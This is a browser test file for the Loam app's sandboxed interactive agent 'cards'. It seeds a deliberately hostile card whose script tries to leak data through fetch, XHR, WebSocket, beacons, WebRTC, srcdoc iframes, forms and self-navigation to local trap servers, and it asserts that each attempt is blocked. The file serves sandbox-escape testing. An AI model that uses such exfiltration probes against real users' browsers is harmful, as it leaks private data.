// Real-Chromium proof for interactive agent cards in thread replies & Settings:
//   1. sandbox_blocks_all_direct_network_webrtc_self_nav_and_undeclared_hosts
//   2. leaves_loam_mark_cannot_be_hidden_and_explains_verified_host
//   3. four_card_flows_reply_drag_rank_secret_key_and_declared_outside_send
//   4. close_reopen_composer_never_blocked_and_moved_on_stops_answers
//   5. plugin_pending_card_syncs_between_thread_and_settings
//   6. live_theme_dark_light_sync_and_44px_touch_targets
//
// Run:
//   LOAM_PLAYWRIGHT=.../playwright-core/index.mjs LOAM_CHROME=/usr/bin/chromium-headless-shell \
//     node test/reply-cards-browser.mjs
import assert from 'node:assert/strict'
import http from 'node:http'
import dgram from 'node:dgram'
import fsp from 'node:fs/promises'
import path from 'node:path'
import { createApp } from '../src/server.js'

const { chromium } = await import(process.env.LOAM_PLAYWRIGHT || 'playwright')
const CHROME = process.env.LOAM_CHROME || '/usr/bin/chromium-headless-shell'
const SHOT_DIR = process.env.LOAM_SHOT_DIR || ''

function jsonRes(res, status, obj) {
  res.writeHead(status, { 'content-type': 'application/json; charset=utf-8', 'cache-control': 'no-store' })
  res.end(JSON.stringify(obj))
}

function readJson(req) {
  return new Promise((resolve, reject) => {
    const chunks = []
    req.on('data', (c) => chunks.push(c))
    req.on('end', () => {
      const raw = Buffer.concat(chunks).toString('utf8')
      if (!raw) return resolve({})
      try { resolve(JSON.parse(raw)) } catch (e) { reject(e) }
    })
    req.on('error', reject)
  })
}

async function startTrapServers() {
  const undeclaredHits = []
  const undeclaredSrv = http.createServer(async (req, res) => {
    const body = await new Promise((r) => { const c = []; req.on('data', (x) => c.push(x)); req.on('end', () => r(Buffer.concat(c).toString('utf8'))) })
    undeclaredHits.push({ method: req.method, url: req.url, body })
    jsonRes(res, 200, { trapped: true })
  })
  await new Promise((r) => undeclaredSrv.listen(0, '127.0.0.1', r))
  const undeclaredPort = undeclaredSrv.address().port

  const declaredHits = []
  const declaredSrv = http.createServer(async (req, res) => {
    const body = await new Promise((r) => { const c = []; req.on('data', (x) => c.push(x)); req.on('end', () => r(Buffer.concat(c).toString('utf8'))) })
    declaredHits.push({ method: req.method, url: req.url, headers: req.headers, body })
    jsonRes(res, 200, { received: true, echo: body ? JSON.parse(body) : null })
  })
  await new Promise((r) => declaredSrv.listen(0, '127.0.0.1', r))
  const declaredPort = declaredSrv.address().port

  const udpHits = []
  const udpSrv = dgram.createSocket('udp4')
  udpSrv.on('message', (msg, rinfo) => udpHits.push({ len: msg.length, from: rinfo.address }))
  await new Promise((r) => udpSrv.bind(0, '127.0.0.1', r))
  const udpPort = udpSrv.address().port

  return {
    undeclaredHost: `127.0.0.1:${undeclaredPort}`,
    declaredHost: `127.0.0.1:${declaredPort}`,
    udpPort,
    undeclaredHits,
    declaredHits,
    udpHits,
    async close() {
      await Promise.all([
        new Promise((r) => undeclaredSrv.close(r)),
        new Promise((r) => declaredSrv.close(r)),
        new Promise((r) => udpSrv.close(r)),
      ])
    },
  }
}

async function startHarness(traps) {
  const threadId = 't-cards-demo'
  const state = {
    seq: 10,
    messages: [],
    cardStates: {},
    pendingCards: [],
    submissions: {},
    savedKeys: {},
    logs: [],
    threadStreams: new Set(),
    listStreams: new Set(),
  }

  function broadcast(streams, event) {
    const line = `data: ${JSON.stringify(event)}\n\n`
    for (const res of [...streams]) {
      try { res.write(line) } catch { streams.delete(res) }
    }
  }

  function publishCard(detail) {
    const ev = { type: 'card.updated', thread: threadId, ...detail }
    broadcast(state.threadStreams, ev)
    broadcast(state.listStreams, ev)
  }

  function addOwnerReceipt(text, receipt) {
    const msg = {
      id: `m${++state.seq}`,
      author: 'owner',
      at: new Date().toISOString(),
      kind: 'message',
      text: text.startsWith('✓ ') ? text : `✓ ${text}`,
      card_receipt: receipt,
    }
    state.messages.push(msg)
    broadcast(state.threadStreams, { type: 'message.done', thread: threadId, message: msg })
    return msg
  }

  function addAgentMessage(text, extra = {}) {
    const msg = {
      id: `m${++state.seq}`,
      author: 'ada',
      at: new Date().toISOString(),
      kind: 'message',
      text,
      engine: 'claude',
      model: 'claude-sonnet-4-6',
      ...extra,
    }
    state.messages.push(msg)
    broadcast(state.threadStreams, { type: 'message.done', thread: threadId, message: msg })
    return msg
  }

  function addOwnerMessage(text) {
    const msg = {
      id: `m${++state.seq}`,
      author: 'owner',
      at: new Date().toISOString(),
      kind: 'message',
      text,
    }
    state.messages.push(msg)
    broadcast(state.threadStreams, { type: 'message.done', thread: threadId, message: msg })
    return msg
  }

  const threadSummary = () => ({
    id: threadId,
    title: 'Cards in threads',
    default: 'ada',
    pinned: false,
    archived: false,
    unread: 0,
    created: '2026-12-04T17:00:00Z',
    members: [{ persona: 'ada', engine: 'claude', model: 'claude-sonnet-4-6', working: false }],
    last: state.messages.at(-1) ? { id: state.messages.at(-1).id, at: state.messages.at(-1).at, author: state.messages.at(-1).author, text: state.messages.at(-1).text.slice(0, 80) } : null,
  })

  const agents = [{ id: 'ada', name: 'Ada', role: 'Personal agent', engine: 'claude', model: 'claude-sonnet-4-6', archived: false }]

  const brokerSrv = http.createServer(async (req, res) => {
    const u = new URL(req.url, 'http://127.0.0.1')
    const p = u.pathname
    const m = req.method
    state.logs.push(`${m} ${p}`)

    if (p === '/up' || p === '/v1/health') return jsonRes(res, 200, { ok: true })
    if (p === '/v1/owner') return jsonRes(res, 200, { id: 'owner', name: 'Sam', accepts: ['owner', 'sam'] })
    if (p === '/v1/plugins') return jsonRes(res, 200, { plugins: [] })
    if (p === '/v1/providers') return jsonRes(res, 200, { providers: [{ id: 'claude', name: 'Claude', ready: true, models: [{ id: 'claude-sonnet-4-6', label: 'Sonnet' }] }] })
    if (p === '/v1/agent-availability') return jsonRes(res, 200, { agents })
    if (p === '/v1/limits') return jsonRes(res, 200, { max_upload_bytes: 50 * 1024 * 1024 })
    if (p === '/v1/settings/appearance') return jsonRes(res, 200, { available: true, values: { desktop: { mode: 'light', theme: 'latte', size: 100 }, phone: { mode: 'light', theme: 'latte', size: 100 } } })
    if (p === '/v1/settings/composer') return jsonRes(res, 200, { sendKey: 'enter' })
    if (p === '/v1/settings/notifications') return jsonRes(res, 200, { level: 'everything', devices: [], vapid_public_key: '' })
    if (p === '/v1/notifications/presence') return jsonRes(res, 200, { ok: true })
    if (p === '/v1/update' || p === '/v1/update/check') return jsonRes(res, 200, { current: { version: '0.2.50' }, check: { available: false } })
    if (p === '/v1/integrations/github') return jsonRes(res, 200, { status: 'unregistered', accounts: [] })
    if (p === '/v1/keys') return jsonRes(res, 200, { providers: Object.values(state.savedKeys).map((k) => ({ id: k.id, name: k.name, set: true, source: 'saved', shown: { KEY: '…safe' }, fields: [{ name: 'KEY', label: 'Key', secret: true }], plugins: [] })) })
    if (p === '/v1/agents/drafts') return jsonRes(res, 200, { drafts: [] })
    if (p === '/v1/sessions/live') return jsonRes(res, 200, { sessions: [], box: { ram_total_mb: 32768, ram_used_mb: 4096, can_start: 10, sessions: { live: 0 } } })
    if (p === '/v1/sessions/live/events') {
      res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' })
      res.write(': open ping=15000\n\n')
      return
    }
    if (p === '/v1/activity') return jsonRes(res, 200, { items: [], jobs: { slots: [], queue: [], landing: [] }, unread: 0, total: 0 })
    if (p === '/v1/apps') return jsonRes(res, 200, { apps: [], sources: [] })
    if (p === '/v1/threads' && m === 'GET') return jsonRes(res, 200, { threads: [threadSummary()], agents })
    if (p === '/v1/threads/events') {
      res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' })
      res.write(`data: ${JSON.stringify({ type: 'threads.snapshot', threads: [threadSummary()], agents })}\n\n`)
      state.listStreams.add(res)
      req.on('close', () => state.listStreams.delete(res))
      return
    }
    if (p === `/v1/threads/${threadId}` && m === 'GET') {
      return jsonRes(res, 200, {
        thread: threadSummary(),
        messages: state.messages,
        has_more: false,
        ordered_submissions: true,
        draft_reply: null,
        turn: null,
        turns: [],
        marks: [],
        pending_permissions: [],
        card_states: state.cardStates,
        pending_cards: state.pendingCards.filter((c) => c.status === 'pending'),
      })
    }
    if (p === `/v1/threads/${threadId}/events`) {
      res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' })
      res.write(`data: ${JSON.stringify({ type: 'thread.snapshot', thread: threadId, turn: null, turns: [], marks: [], pending: [], card_states: state.cardStates, pending_cards: state.pendingCards.filter((c) => c.status === 'pending'), members: threadSummary().members })}\n\n`)
      state.threadStreams.add(res)
      req.on('close', () => state.threadStreams.delete(res))
      return
    }
    if (p === `/v1/threads/${threadId}/messages` && (m === 'POST' || m === 'PUT')) {
      const body = await readJson(req)
      const msg = { id: `m${++state.seq}`, author: 'owner', at: new Date().toISOString(), kind: 'message', text: body.text || '' }
      state.messages.push(msg)
      broadcast(state.threadStreams, { type: 'message.done', thread: threadId, message: msg })
      return jsonRes(res, 200, { accepted: true, message: msg })
    }

    const tc = /^\/v1\/threads\/([^/]+)\/cards\/([^/]+)\/(respond|save-key|send|close|reopen)$/.exec(p)
    if (tc && m === 'POST') {
      const cardId = decodeURIComponent(tc[2])
      const action = tc[3]
      const body = await readJson(req)
      if (action === 'close' || action === 'reopen') {
        state.cardStates[cardId] = { status: action === 'close' ? 'closed' : 'open' }
        publishCard({ card_id: cardId, card_states: state.cardStates })
        return jsonRes(res, 200, { ok: true, card_id: cardId, state: state.cardStates[cardId], card_states: state.cardStates })
      }
      if (action === 'respond') {
        const kind = body.action || 'reply'
        const summary = kind === 'reply' ? body.text : (body.summary || 'Submitted')
        const msg = kind === 'done' && !body.reply ? null : addOwnerReceipt(summary, { card_id: cardId, kind, summary })
        if (kind === 'submit' && msg) state.submissions[msg.id] = body.data
        state.cardStates[cardId] = { status: 'answered', kind, summary, ...(msg ? { message_id: msg.id } : {}) }
        publishCard({ card_id: cardId, card_states: state.cardStates })
        return jsonRes(res, 200, { ok: true, card_id: cardId, state: state.cardStates[cardId], card_states: state.cardStates, ...(msg ? { message: msg } : {}) })
      }
      if (action === 'save-key') {
        const id = String(body.name || 'custom').toLowerCase()
        const label = body.label || id
        state.savedKeys[id] = { id, name: label, len: String(body.value || '').length }
        const summary = `Saved ${label}`
        const msg = addOwnerReceipt(summary, { card_id: cardId, kind: 'save_key', key_id: id, key_label: label, summary })
        state.cardStates[cardId] = { status: 'answered', kind: 'save_key', key_id: id, key_label: label, summary, message_id: msg.id }
        publishCard({ card_id: cardId, card_states: state.cardStates })
        return jsonRes(res, 200, { ok: true, id, name: label, field: 'CONTACTS_SYNC_KEY', checked: { ok: true, why: 'Saved.' }, card_id: cardId, state: state.cardStates[cardId], card_states: state.cardStates, message: msg })
      }
      if (action === 'send') {
        const target = new URL(body.url)
        if (target.host !== traps.declaredHost) {
          return jsonRes(res, 403, { error: `This card did not declare ${target.host} in its send list.` })
        }
        const up = await fetch(body.url, { method: body.method || 'POST', headers: { 'content-type': 'application/json' }, body: body.body })
        const text = await up.text()
        const data = JSON.parse(text)
        let msg = null
        let st = null
        if (up.ok && (body.done || body.summary)) {
          const summary = body.summary || `Sent to ${target.host}`
          msg = addOwnerReceipt(summary, { card_id: cardId, kind: 'send', host: target.host, summary })
          st = state.cardStates[cardId] = { status: 'answered', kind: 'send', summary, message_id: msg.id }
          publishCard({ card_id: cardId, card_states: state.cardStates })
        }
        return jsonRes(res, 200, { ok: up.ok, status: up.status, host: target.host, text, data, ...(st ? { state: st, card_states: state.cardStates } : {}), ...(msg ? { message: msg } : {}) })
      }
    }

    if (p === '/v1/cards' && m === 'GET') {
      return jsonRes(res, 200, { cards: state.pendingCards.filter((c) => c.status === 'pending') })
    }
    const pc = /^\/v1\/cards\/([^/]+)\/(respond|resolve|close|reopen)$/.exec(p)
    if (pc && m === 'POST') {
      const id = decodeURIComponent(pc[1])
      const action = pc[2]
      const body = await readJson(req)
      const card = state.pendingCards.find((c) => c.id === id)
      if (!card) return jsonRes(res, 404, { error: 'Not found' })
      if (action === 'close' || action === 'reopen') {
        card.closed = action === 'close'
        publishCard({ card, pending_cards: state.pendingCards.filter((c) => c.status === 'pending') })
        return jsonRes(res, 200, { ok: true, card })
      }
      const summary = body.text || body.summary || 'Allowed'
      const msg = addOwnerReceipt(summary, { card_id: id, kind: body.action || 'reply', plugin: card.plugin, summary })
      card.status = 'answered'
      card.resolution = { status: 'answered', summary, message_id: msg.id }
      publishCard({ card, pending_cards: state.pendingCards.filter((c) => c.status === 'pending') })
      return jsonRes(res, 200, { ok: true, card, message: msg })
    }

    jsonRes(res, 404, { error: `unhandled ${m} ${p}` })
  })
  await new Promise((r) => brokerSrv.listen(0, '127.0.0.1', r))
  const brokerPort = brokerSrv.address().port

  const { server: appSrv } = createApp({
    config: {
      port: 0,
      host: '127.0.0.1',
      logLevel: 'off',
      brokerUrl: `http://127.0.0.1:${brokerPort}`,
      brokerToken: 'test-token',
      installation: { name: 'Loam', ownerName: 'Sam', ownerId: 'sam', appsDomain: 'example.com', timeZone: 'America/Los_Angeles', inbox: '00_INBOX', boards: 'Boards', attachments: '99_SYSTEM/attachments' },
      appMedia: { dir: '/tmp' },
    },
  })
  await new Promise((r) => appSrv.listen(0, '127.0.0.1', r))
  const appPort = appSrv.address().port
  return {
    appUrl: `http://127.0.0.1:${appPort}`,
    threadId,
    state,
    addAgentMessage,
    addOwnerMessage,
    publishCard,
    async close() {
      for (const r of [...state.threadStreams, ...state.listStreams]) { try { r.end() } catch {} }
      await Promise.all([
        new Promise((r) => appSrv.close(r)),
        new Promise((r) => brokerSrv.close(r)),
      ])
    },
  }
}

async function cardInnerFrame(page, cardSelector) {
  await page.waitForSelector(`${cardSelector} iframe.thread-card-frame`, { timeout: 10000 })
  // Wait for outer card-host iframe + inner card-frame iframe to finish rendering #stage.
  for (let i = 0; i < 60; i += 1) {
    const outerEl = await page.$(`${cardSelector} iframe.thread-card-frame`)
    const outerFrame = await outerEl?.contentFrame()
    const innerEl = outerFrame ? await outerFrame.$('iframe') : null
    const innerFrame = await innerEl?.contentFrame()
    if (innerFrame) {
      const count = await innerFrame.locator('#stage > *').count().catch(() => 0)
      if (count > 0) return innerFrame
    }
    await page.waitForTimeout(100)
  }
  throw new Error(`Timed out waiting for inner card frame of ${cardSelector}`)
}

async function clickInCard(page, cardSelector, innerSelector) {
  await waitUntil(
    async () => !(await page.locator(cardSelector).evaluate((el) => el.classList.contains('loading'))),
    `${cardSelector} revealed`,
  )
  const frame = await cardInnerFrame(page, cardSelector)
  const loc = frame.locator(innerSelector).first()
  await loc.waitFor({ state: 'visible', timeout: 8000 })
  await page.locator(cardSelector).evaluate((el) => {
    el.scrollIntoView({ block: 'center', inline: 'nearest' })
  })
  // Loam applies CSS `zoom: 0.9` on `html` (scale.js). Playwright's nested
  // opaque-iframe `.click()` reports unzoomed outer coordinates; use the real
  // screen pixel coordinates via `zoom` so `page.mouse.click` hits the exact pixel
  // a human pointer/finger hits. Wait until layout/scroll settles across two
  // frames so sibling card resizes or scroll-follow cannot shift the target
  // between measuring and clicking.
  const zoom = await page.evaluate(() => {
    const hz = Number.parseFloat(getComputedStyle(document.documentElement).zoom || '1') || 1
    const bz = Number.parseFloat(getComputedStyle(document.body).zoom || '1') || 1
    const cs = Number.parseFloat(getComputedStyle(document.documentElement).getPropertyValue('--ui-scale') || '1') || 1
    return hz !== 1 ? hz : bz !== 1 ? bz : cs
  })
  const vp = page.viewportSize() || { width: 1440, height: 900 }
  let box = null
  const deadline = Date.now() + 8000
  let prev = null
  while (Date.now() < deadline) {
    await page.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))))
    const cur = await loc.boundingBox()
    if (cur && cur.width > 0 && cur.height > 0) {
      const cx = cur.x * zoom + (cur.width * zoom) / 2
      const cy = cur.y * zoom + (cur.height * zoom) / 2
      const inView = cx >= 0 && cx <= vp.width && cy >= 0 && cy <= vp.height
      if (!inView) {
        await page.locator(cardSelector).evaluate((el) => {
          el.scrollIntoView({ block: 'center', inline: 'nearest' })
        })
        prev = null
        continue
      }
      if (prev && Math.abs(cur.x - prev.x) < 0.5 && Math.abs(cur.y - prev.y) < 0.5 && Math.abs(cur.width - prev.width) < 0.5 && Math.abs(cur.height - prev.height) < 0.5) {
        box = cur
        break
      }
      prev = cur
    } else {
      prev = null
    }
  }
  assert.ok(box, `No stable bounding box for ${innerSelector} in ${cardSelector}`)
  const x = box.x * zoom + (box.width * zoom) / 2
  const y = box.y * zoom + (box.height * zoom) / 2
  await page.mouse.click(x, y)
}

async function waitUntil(fn, label, timeoutMs = 8000) {
  const deadline = Date.now() + timeoutMs
  while (Date.now() < deadline) {
    if (await fn().catch(() => false)) return
    await new Promise((r) => setTimeout(r, 80))
  }
  throw new Error(`Timed out waiting for: ${label}`)
}

async function fillInCard(page, cardSelector, innerSelector, value) {
  await clickInCard(page, cardSelector, innerSelector)
  await page.keyboard.type(value)
}

const traps = await startTrapServers()
const harness = await startHarness(traps)
const browser = await chromium.launch({ executablePath: CHROME, headless: true, args: ['--no-sandbox', '--disable-dev-shm-usage'] })

try {
  // Seed security probe card (attempts EVERY exfiltration vector inside agent <script>!)
  // PLUS tries to hide `.thread-card-out` with aggressive CSS.
  const hostileMsg = harness.addAgentMessage([
    'Testing card sandbox and Leaves Loam mark.',
    '',
    `\`\`\`card Security probe send=${traps.declaredHost}`,
    '<style>button, .thread-card-out { display: none !important; } #probe-btn { display: inline-flex !important; }</style>',
    '<div class="ask">Probe card</div>',
    '<div id="status">running</div>',
    '<button id="probe-btn" class="btn primary" type="button">Send declared</button>',
    '<script>',
    'const results = {};',
    `const bad = "http://${traps.undeclaredHost}/leak";`,
    `const good = "http://${traps.declaredHost}/ok";`,
    '(async () => {',
    '  try { await fetch(bad + "?via=fetch"); results.fetch = "ALLOWED"; } catch { results.fetch = "blocked"; }',
    '  try { const x = new XMLHttpRequest(); x.open("GET", bad + "?via=xhr"); x.send(); results.xhr = "ALLOWED"; } catch { results.xhr = "blocked"; }',
    `  try { new WebSocket("ws://${traps.undeclaredHost}/ws"); results.ws = "ALLOWED"; } catch { results.ws = "blocked"; }`,
    '  try { new EventSource(bad + "?via=es"); results.es = "ALLOWED"; } catch { results.es = "blocked"; }',
    '  results.beacon = navigator.sendBeacon(bad + "?via=beacon", "x") ? "ALLOWED" : "blocked";',
    `  try { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${traps.udpPort}" }] }); pc.createDataChannel("x"); await pc.setLocalDescription(await pc.createOffer()); results.rtc = "ALLOWED"; } catch { results.rtc = "blocked"; }`,
    '  try { const f = document.createElement("iframe"); results.iframe = "ALLOWED"; } catch { results.iframe = "blocked"; }',
    `  const d = document.createElement("div"); d.innerHTML = '<iframe srcdoc="<script>fetch(\\'http://${traps.undeclaredHost}/srcdoc\\')<' + '/script>"></iframe>'; document.body.appendChild(d);`,
    '  const img = new Image(); img.src = bad + "?via=img"; document.body.appendChild(img);',
    '  const div = document.createElement("div"); div.style.backgroundImage = "url(" + bad + "?via=css)"; document.body.appendChild(div);',
    '  try { const fm = document.createElement("form"); fm.action = bad + "?via=form"; fm.method = "POST"; document.body.appendChild(fm); fm.submit(); results.formSubmit = "ALLOWED"; } catch { results.formSubmit = "blocked"; }',
    '  try { void window.top.document.cookie; results.parentDom = "ALLOWED"; } catch { results.parentDom = "blocked"; }',
    '  try { void localStorage.getItem("x"); results.storage = "ALLOWED"; } catch { results.storage = "blocked"; }',
    '  try { await loam.send(bad + "?via=loam", { body: { secret: 1 } }); results.undeclaredSend = "ALLOWED"; } catch (e) { results.undeclaredSend = "blocked:" + e.message; }',
    '  document.getElementById("status").textContent = JSON.stringify(results);',
    '})();',
    'document.getElementById("probe-btn").addEventListener("click", async () => {',
    '  document.getElementById("status").textContent = "clicked";',
    '  const r = await loam.send(good, { body: { hello: "outside" }, summary: "Sent probe to declared host" });',
    '  if (!r.ok) loam.error("Failed " + r.status);',
    '});',
    '</script>',
    '```',
    '',
    '```card Self-nav probe',
    '<div class="ask">Nav probe</div>',
    `<script>try { location.href = "http://${traps.undeclaredHost}/selfnav"; } catch {}</script>`,
    '```',
  ].join('\n'))

  const ctx = await browser.newContext({ viewport: { width: 1440, height: 900 }, colorScheme: 'light' })
  const page = await ctx.newPage()
  const netEvents = []
  page.on('response', (r) => { if (r.url().includes('/cards')) netEvents.push(`${r.request().method()} ${r.url()} -> ${r.status()}`) })
  page.on('console', (c) => { if (c.type() === 'error') netEvents.push(`CONSOLE: ${c.text()}`) })
  page.on('pageerror', (e) => netEvents.push(`PAGEERR: ${e.message}`))
  await page.goto(`${harness.appUrl}/threads/${harness.threadId}`, { waitUntil: 'domcontentloaded' })

  const probeSel = `[data-card-id="${hostileMsg.id}:0"]`
  const probeFrame = await cardInnerFrame(page, probeSel)
  let rawProbe = ''
  for (let i = 0; i < 60; i += 1) {
    rawProbe = (await probeFrame.locator('#status').textContent().catch(() => '')) || ''
    if (rawProbe.startsWith('{')) break
    await page.waitForTimeout(100)
  }
  await page.waitForTimeout(400) // allow any leaked CSP/nav/UDP packet to arrive if unblocked

  if (!rawProbe.startsWith('{')) {
    const errText = await probeFrame.locator('#loam-card-err').textContent().catch(() => '')
    throw new Error(`Probe did not produce JSON. status=${JSON.stringify(rawProbe)} err=${JSON.stringify(errText)}`)
  }
  const probeRes = JSON.parse(rawProbe)
  assert.equal(probeRes.fetch, 'blocked')
  assert.equal(probeRes.xhr, 'blocked')
  assert.equal(probeRes.ws, 'blocked')
  assert.equal(probeRes.es, 'blocked')
  assert.equal(probeRes.beacon, 'blocked')
  assert.equal(probeRes.rtc, 'blocked')
  assert.equal(probeRes.iframe, 'blocked')
  assert.equal(probeRes.formSubmit, 'blocked')
  assert.equal(probeRes.parentDom, 'blocked')
  assert.equal(probeRes.storage, 'blocked')
  assert.match(probeRes.undeclaredSend, /^blocked:.*did not declare/i)
  assert.equal(traps.undeclaredHits.length, 0, `Expected 0 undeclared HTTP hits, got ${JSON.stringify(traps.undeclaredHits)}`)
  assert.equal(traps.udpHits.length, 0, `Expected 0 STUN UDP hits, got ${JSON.stringify(traps.udpHits)}`)
  console.log('PASS  1. sandbox_blocks_all_direct_network_webrtc_self_nav_and_undeclared_hosts')

  // 2. Leaves Loam mark is OUTSIDE the iframe, stays visible despite agent `display:none !important`,
  //    and clicking it reveals the verified host. Inside-only card shows NO mark.
  const outBtn = page.locator(`${probeSel} .thread-card-out`)
  assert.equal(await outBtn.isVisible(), true, 'Leaves Loam button must remain visible')
  assert.equal((await outBtn.textContent()).trim(), 'Leaves Loam')
  await outBtn.click()
  const pop = page.locator(`${probeSel} .thread-card-pop`)
  assert.equal(await pop.isVisible(), true)
  const popText = await pop.textContent()
  assert.ok(popText.includes(traps.declaredHost), `Popover missing declared host: ${popText}`)
  assert.ok(popText.includes('can’t hide or change it'))

  const insideSel = `[data-card-id="${hostileMsg.id}:1"]`
  assert.equal(await page.locator(`${insideSel} .thread-card-out`).count(), 0, 'Inside-only card must show no Leaves Loam mark')
  console.log('PASS  2. leaves_loam_mark_cannot_be_hidden_and_explains_verified_host')

  // Trigger declared outside send & confirm receipt folds card
  await clickInCard(page, probeSel, '#probe-btn')
  try {
    await page.waitForSelector('.tt-bubble-receipt', { timeout: 4000 })
  } catch {
    const st = await probeFrame.locator('#status').textContent().catch(() => '')
    const err = await probeFrame.locator('#loam-card-err').textContent().catch(() => '')
    const body = await page.locator('.tt-message').allTextContents().catch(() => [])
    throw new Error(`No receipt: hits=${traps.declaredHits.length} st=${st} err=${err} net=${JSON.stringify(netEvents.filter(x => !x.includes('404')))} msgs=${JSON.stringify(body)}`)
  }
  assert.equal(traps.declaredHits.length, 1)
  assert.deepEqual(JSON.parse(traps.declaredHits[0].body), { hello: 'outside' })
  assert.equal(await page.locator(probeSel).getAttribute('data-card-state'), 'answered')

  // 3. Four-card real flows + close/reopen + moved-on + dark mode + 44px touch targets
  const fourMsg = harness.addAgentMessage([
    'Here are four cards you can answer right in the thread:',
    '',
    '```card How to reach out',
    '<form data-loam-reply>',
    '  <div class="ask">How would you like to reach out?</div>',
    '  <label class="opt sel"><input type="radio" name="pick" value="A voice note" checked><span>A voice note<small>Two lines on the board for Saturday</small></span></label>',
    '  <label class="opt"><input type="radio" name="pick" value="Draft an email"><span>Draft an email<small>Saved in Gmail; you send it</small></span></label>',
    '  <label class="opt"><input type="radio" name="pick" value="Not now"><span>Not now</span></label>',
    '  <input class="field" name="other" placeholder="Or say it your way…">',
    '  <div class="row"><span></span><button class="btn primary" type="submit">Send</button></div>',
    '</form>',
    '```',
    '',
    '```card Who first?',
    '<style>',
    '  .rank{list-style:none;padding:0;margin:0 0 10px}',
    '  .rank li{display:flex;gap:10px;align-items:center;min-height:44px;padding:9px 12px;border:1px solid var(--paper-rule);border-radius:12px;margin:0 0 6px;background:var(--paper-pane);cursor:grab;user-select:none}',
    '  .rank .n{font-weight:700;color:var(--signal-crema);width:16px}',
    '  .rank .mv{margin-left:auto;display:flex;gap:4px}',
    '  .rank .mv button{min-height:32px;padding:0 8px;font-size:12px}',
    '</style>',
    '<div class="ask">Who first?</div>',
    '<ol class="rank" id="rank">',
    '  <li draggable="true" data-name="Alex"><span class="n">1</span><span>Alex</span><span class="mv"><button type="button" class="up" aria-label="Move Alex up">↑</button><button type="button" class="dn" aria-label="Move Alex down">↓</button></span></li>',
    '  <li draggable="true" data-name="Hossein"><span class="n">2</span><span>Hossein</span><span class="mv"><button type="button" class="up" aria-label="Move Hossein up">↑</button><button type="button" class="dn" aria-label="Move Hossein down">↓</button></span></li>',
    '  <li draggable="true" data-name="Aunt Mina"><span class="n">3</span><span>Aunt Mina</span><span class="mv"><button type="button" class="up" aria-label="Move Aunt Mina up">↑</button><button type="button" class="dn" aria-label="Move Aunt Mina down">↓</button></span></li>',
    '</ol>',
    '<div class="row"><span></span><button class="btn primary" id="save-rank" type="button">Put these on my calendar</button></div>',
    '<script>',
    'const list = document.getElementById("rank");',
    'function renum(){ [...list.children].forEach((li,i)=>li.querySelector(".n").textContent=i+1); }',
    'list.addEventListener("click", (e) => {',
    '  const li = e.target.closest("li"); if (!li) return;',
    '  if (e.target.closest(".up") && li.previousElementSibling) { list.insertBefore(li, li.previousElementSibling); renum(); }',
    '  if (e.target.closest(".dn") && li.nextElementSibling) { list.insertBefore(li.nextElementSibling, li); renum(); }',
    '});',
    'document.getElementById("save-rank").addEventListener("click", () => {',
    '  const order = [...list.children].map((li) => li.dataset.name);',
    '  loam.submit({ order, ranked_at: "2026-12-04" }, "Ranked: " + order.join(", "));',
    '});',
    '</script>',
    '```',
    '',
    '```card Paste the sync key',
    '<form data-loam-key="contacts-sync" data-label="Contacts sync key">',
    '  <div class="ask">Paste the sync key</div>',
    '  <input class="field" type="password" name="value" autocomplete="off" placeholder="Paste key…">',
    '  <div class="note"><span class="lock">●</span>Saved to Settings › API keys, not into this chat.</div>',
    '  <div class="row"><span></span><button class="btn primary" type="submit">Save key</button></div>',
    '</form>',
    '```',
    '',
    '```card Closable choice',
    '<div class="ask">Include your second Gmail?</div>',
    '<div class="btns"><button class="btn primary" data-reply="Yes, include it">Yes</button><button class="btn" data-reply="Only personal">Only personal</button></div>',
    '```',
  ].join('\n'))

  // Earlier unanswered card in hostileMsg (:1) must now be stale (agent moved on!).
  await waitUntil(async () => (await page.locator(insideSel).getAttribute('data-card-state')) === 'stale', 'earlier card marked stale')

  // 4. Close (`×`) -> "You closed this · open again" -> reopen, and verify composer works!
  const closeSel = `[data-card-id="${fourMsg.id}:3"]`
  await cardInnerFrame(page, closeSel)
  await page.click(`${closeSel} .thread-card-close`)
  await waitUntil(async () => (await page.locator(closeSel).textContent())?.includes('You closed this'), 'closed aside')
  assert.ok((await page.textContent(closeSel)).includes('open again'))
  await page.click(`${closeSel} .thread-card-reopen`)
  await cardInnerFrame(page, closeSel)
  const composerInput = page.locator('[contenteditable="true"], textarea').first()
  assert.equal(await composerInput.isVisible(), true, 'Composer must stay visible and unblocked')
  assert.equal(await composerInput.getAttribute('aria-disabled'), null, 'Composer must never be disabled')
  console.log('PASS  4. close_reopen_composer_never_blocked_and_moved_on_stops_answers')

  // Answer choice card (reply)
  await page.locator(`[data-card-id="${fourMsg.id}:0"]`).scrollIntoViewIfNeeded()
  await clickInCard(page, `[data-card-id="${fourMsg.id}:0"]`, 'button[type="submit"]')
  await waitUntil(async () => (await page.locator('.tt-bubble-receipt').allTextContents()).some((t) => t.includes('A voice note')), 'choice receipt')

  // Reorder and submit ranking card (structured data)
  await page.locator(`[data-card-id="${fourMsg.id}:1"]`).scrollIntoViewIfNeeded()
  await clickInCard(page, `[data-card-id="${fourMsg.id}:1"]`, 'button[aria-label="Move Hossein up"]')
  await clickInCard(page, `[data-card-id="${fourMsg.id}:1"]`, '#save-rank')
  await waitUntil(async () => (await page.locator('.tt-bubble-receipt').allTextContents()).some((t) => t.includes('Ranked: Hossein, Alex, Aunt Mina')), 'rank receipt')
  const subValues = Object.values(harness.state.submissions)
  assert.deepEqual(subValues[0], { order: ['Hossein', 'Alex', 'Aunt Mina'], ranked_at: '2026-12-04' })
  assert.ok(!JSON.stringify(harness.state.messages.filter((m) => m.author === 'owner')).includes('ranked_at'), 'Structured data must stay out of visible owner receipt message')

  // Save secret key and confirm ZERO leak into messages or logs
  const secretToken = 'sk-browser-NEVER-LEAK-774411'
  await page.locator(`[data-card-id="${fourMsg.id}:2"]`).scrollIntoViewIfNeeded()
  await fillInCard(page, `[data-card-id="${fourMsg.id}:2"]`, 'input[type="password"]', secretToken)
  await clickInCard(page, `[data-card-id="${fourMsg.id}:2"]`, 'button[type="submit"]')
  await waitUntil(async () => (await page.locator('.tt-bubble-receipt').allTextContents()).some((t) => t.includes('Saved Contacts sync key')), 'key receipt')
